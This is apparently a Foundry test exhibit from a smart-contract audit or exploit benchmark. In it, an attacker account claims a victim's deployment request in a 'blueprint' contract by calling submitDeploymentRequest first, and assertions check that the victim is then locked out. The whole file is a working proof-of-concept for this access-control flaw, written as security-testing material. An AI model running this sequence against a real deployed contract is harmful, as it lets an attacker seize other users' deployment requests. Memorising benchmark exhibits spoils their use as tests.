// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_397_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = vm.addr(0xB0B);
        address attacker = vm.addr(0xBAD);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pidA = keccak256("project-A");
        bytes32 pidB = keccak256("project-B");
        bytes32 reqA = _createDeploymentRequest(victim, pidA);
        bytes32 reqB = _createDeploymentRequest(victim, pidB);

        vm.prank(victim);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidA, reqA)
        );
        assertTrue(okBefore, "legitimate claim before attack failed");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pidB, reqB);

        (, address worker) = blueprint.requestDeploymentStatus(reqB);
        assertEq(worker, attacker, "attacker did not claim request");

        vm.prank(victim);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidB, reqB)
        );
        assertFalse(okAfter, "victim could still claim after attacker");
    }

    function _createDeploymentRequest(address user, bytes32 pid) private returns (bytes32) {
        vm.prank(user);
        return blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "https://server");
    }
}
